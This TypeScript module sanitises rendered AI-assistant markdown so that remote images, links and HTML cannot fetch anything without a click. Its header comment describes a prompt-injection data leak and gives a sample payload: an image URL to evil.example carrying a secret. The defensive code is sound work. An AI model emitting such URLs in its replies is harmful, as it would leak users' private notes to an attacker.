// Safe rendering of model output (audit A49). A prompt-injected reply can try
// to leak note text through a URL the renderer fetches on its own, e.g.
// `![x](https://evil.example/?d=<secret>)`. Two layers:
//   1. defangMarkdown(): before rendering, remote image syntax becomes a plain
//      link and raw HTML tags (except a few attribute-less formatting tags) are
//      escaped, so nothing remote is requested while the markdown renders.
//   2. neutralizeRendered(): after rendering, any remote media left in the DOM
//      is replaced by a placeholder that shows the URL as text, external links
//      lose their href and show the full URL, and URL-bearing attributes go.
// Opening a remote URL always takes a deliberate click.
// AGENT NOTE: vault links (class internal-link, relative paths, app:// images)
// must keep working. AGENT AVOID: loosening SAFE_TAGS to tags with attributes.

const SAFE_TAGS = new Set([
  "b", "i", "em", "strong", "u", "s", "del", "ins", "mark", "small", "sub", "sup", "kbd",
  "br", "hr", "p", "ul", "ol", "li", "blockquote", "details", "summary",
  "h1", "h2", "h3", "h4", "h5", "h6", "table", "thead", "tbody", "tr", "th", "td", "span", "div", "code", "pre",
]);

const REMOTE_RX = /^\s*(?:(?:https?|ftp|wss?):)?\/\//i;
const SCHEME_RX = /^\s*([a-z][a-z0-9+.-]*):/i;
// Schemes that stay inside the app and fetch nothing remote.
const LOCAL_MEDIA_SCHEMES = new Set(["app", "capacitor", "blob"]);
const SAFE_DATA_IMAGE = /^\s*data:image\/(?:png|jpe?g|gif|webp|avif);/i;

export const BLOCKED_IMAGE_LABEL = "Blocked remote image";

/** True for a URL that would make a network request or leave the app (http, //host, mailto:, obsidian:, …). */
export function isExternalUrl(url: string | null | undefined): boolean {
  if (!url) return false;
  if (REMOTE_RX.test(url)) return true;
  const m = url.match(SCHEME_RX);
  if (!m) return false; // relative path / anchor
  const scheme = m[1].toLowerCase();
  return !LOCAL_MEDIA_SCHEMES.has(scheme) && scheme !== "data";
}

/** True when a media src (img/video/…) is safe to load: vault/app URLs, relative paths, raster data URIs. */
export function isSafeMediaSrc(src: string | null | undefined): boolean {
  if (!src) return true;
  if (REMOTE_RX.test(src)) return false;
  const m = src.match(SCHEME_RX);
  if (!m) return true;
  const scheme = m[1].toLowerCase();
  if (LOCAL_MEDIA_SCHEMES.has(scheme)) return true;
  return scheme === "data" && SAFE_DATA_IMAGE.test(src);
}

// Split markdown into code (left untouched) and prose (rewritten) segments.
function mapOutsideCode(md: string, fn: (prose: string) => string): string {
  const out: string[] = [];
  const lines = md.split("\n");
  let fence: string | null = null;
  let buf: string[] = [];
  const flushProse = () => {
    if (buf.length === 0) return;
    out.push(mapOutsideInlineCode(buf.join("\n"), fn));
    buf = [];
  };
  for (const line of lines) {
    const m = line.match(/^\s{0,3}(`{3,}|~{3,})/);
    if (fence) {
      out.push(line);
      if (m && m[1][0] === fence[0] && m[1].length >= fence.length && line.trim() === m[1]) fence = null;
      continue;
    }
    if (m) {
      flushProse();
      fence = m[1];
      out.push(line);
      continue;
    }
    buf.push(line);
  }
  flushProse();
  return out.join("\n");
}

function mapOutsideInlineCode(text: string, fn: (prose: string) => string): string {
  const parts = text.split(/(`+[^`]*?`+)/g);
  const out: string[] = [];
  let prose = "";
  for (let i = 0; i < parts.length; i++) {
    const p = parts[i];
    if (i % 2 === 0) {
      prose += p;
      continue;
    }
    // A backtick span that starts inside an open HTML tag is part of the tag (an
    // attribute value), not code: keep it in the prose so the tag is escaped whole.
    if (/<\/?[a-zA-Z][^>]*$/.test(prose)) {
      prose += p;
      continue;
    }
    out.push(fn(prose), p);
    prose = "";
  }
  out.push(fn(prose));
  return out.join("");
}

function defangProse(text: string): string {
  // Inline remote images: ![alt](url "title") -> [Blocked remote image: alt](url)
  let t = text.replace(
    /!\[([^\]\n]*)\]\(\s*<?([^)\s>]+)>?(?:\s+(?:"[^"]*"|'[^']*'))?\s*\)/g,
    (whole, alt: string, url: string) =>
      isSafeMediaSrc(url) ? whole : `[${BLOCKED_IMAGE_LABEL}${alt.trim() ? `: ${alt.trim()}` : ""}](${url})`
  );
  // Reference-style images (![alt][ref], ![ref][]) — the target is defined
  // elsewhere, so they always become links.
  t = t.replace(/!\[([^\]\n]*)\]\[([^\]\n]*)\]/g, (_w, alt: string, ref: string) => `[${BLOCKED_IMAGE_LABEL}: ${alt}][${ref || alt}]`);
  // Raw HTML: escape every tag except attribute-less formatting tags. Autolinks
  // (<https://…>) and HTML comments are left to the renderer / link pass.
  t = t.replace(/<(\/?)([a-zA-Z][a-zA-Z0-9-]*)([^>]*)>/g, (whole, slash: string, name: string, rest: string) => {
    if (rest.startsWith(":")) return whole; // autolink <scheme:…>
    const tag = name.toLowerCase();
    const bare = rest.trim() === "" || rest.trim() === "/";
    if (SAFE_TAGS.has(tag) && bare) return whole;
    return `&lt;${slash}${name}${rest}&gt;`;
  });
  return t;
}

/** Rewrite assistant markdown so rendering it fetches nothing remote. Code blocks and inline code are untouched. */
export function defangMarkdown(md: string): string {
  if (!md) return md;
  return mapOutsideCode(md, defangProse);
}

const MEDIA_SELECTOR = "img, picture, video, audio, source, track, iframe, frame, object, embed, image, use, input[type=image]";
const DROP_SELECTOR = "script, style, link, meta, base, form";
const URL_ATTRS = ["src", "srcset", "poster", "background", "data", "formaction", "action", "xlink:href", "ping", "lowsrc", "dynsrc"];

export interface NeutralizeOptions {
  /** Opens a URL after a deliberate click. Defaults to window.open with noopener. */
  openUrl?: (url: string) => void;
}

function defaultOpen(url: string): void {
  try {
    window.open(url, "_blank", "noopener,noreferrer");
  } catch {
    /* blocked by the host */
  }
}

function mediaUrl(el: Element): string {
  for (const a of ["src", "srcset", "data", "poster", "href", "xlink:href"]) {
    const v = el.getAttribute(a);
    if (v) return v.trim().split(/\s+/)[0];
  }
  return "";
}

function makeOpenButton(doc: Document, url: string, open: (u: string) => void, label: string): HTMLButtonElement {
  const btn = doc.createElement("button");
  btn.className = "gstack-bar2-ext-open";
  btn.type = "button";
  btn.textContent = label;
  btn.setAttribute("aria-label", `Open ${url} in your browser`);
  btn.addEventListener("click", (e) => {
    e.preventDefault();
    e.stopPropagation();
    open(url);
  });
  return btn;
}

/**
 * Make rendered assistant output inert: remote media become placeholders,
 * external links show their URL and open only from an explicit button, and
 * URL-bearing attributes / inline styles with url() are removed. Returns the
 * number of remote items neutralized.
 */
export function neutralizeRendered(root: HTMLElement, opts: NeutralizeOptions = {}): number {
  const open = opts.openUrl ?? defaultOpen;
  const doc = root.ownerDocument ?? activeDocument;
  let count = 0;

  root.querySelectorAll(DROP_SELECTOR).forEach((el) => el.remove());

  root.querySelectorAll(MEDIA_SELECTOR).forEach((el) => {
    const url = mediaUrl(el);
    const srcsetRemote = (el.getAttribute("srcset") ?? "").split(",").some((part) => !isSafeMediaSrc(part.trim().split(/\s+/)[0]));
    const isFrame = /^(iframe|frame|object|embed)$/i.test(el.tagName);
    if (!isFrame && isSafeMediaSrc(url) && !srcsetRemote && !(el.tagName.toLowerCase() === "use" && isExternalUrl(url))) return;
    count++;
    const ph = doc.createElement("span");
    ph.className = "gstack-bar2-blocked-media";
    const alt = el.getAttribute("alt")?.trim();
    const text = doc.createElement("span");
    text.className = "gstack-bar2-blocked-media-text";
    text.textContent = `${BLOCKED_IMAGE_LABEL}${alt ? ` (${alt})` : ""}: ${url || "(no address)"}`;
    ph.appendChild(text);
    if (url && isExternalUrl(url)) ph.appendChild(makeOpenButton(doc, url, open, "Open"));
    el.replaceWith(ph);
  });

  root.querySelectorAll("a[href]").forEach((a) => {
    const href = a.getAttribute("href") ?? "";
    if (a.classList.contains("internal-link") || !isExternalUrl(href)) return;
    count++;
    a.removeAttribute("href");
    a.removeAttribute("target");
    a.setAttribute("data-external-href", href);
    a.setAttribute("title", href);
    a.classList.add("gstack-bar2-ext-link");
    a.classList.remove("external-link");
    const label = (a.textContent ?? "").trim();
    if (label !== href) {
      const shown = doc.createElement("span");
      shown.className = "gstack-bar2-ext-url";
      shown.textContent = ` (${href})`;
      a.appendChild(shown);
    }
    a.after(makeOpenButton(doc, href, open, "↗"));
  });

  root.querySelectorAll("*").forEach((el) => {
    for (const attr of URL_ATTRS) {
      const v = el.getAttribute(attr);
      if (v !== null && (attr !== "src" || !isSafeMediaSrc(v))) el.removeAttribute(attr);
    }
    const style = el.getAttribute("style");
    if (style && /url\s*\(|@import|expression\s*\(/i.test(style)) el.removeAttribute("style");
    for (const a of [...el.attributes]) if (/^on/i.test(a.name)) el.removeAttribute(a.name);
  });
  return count;
}
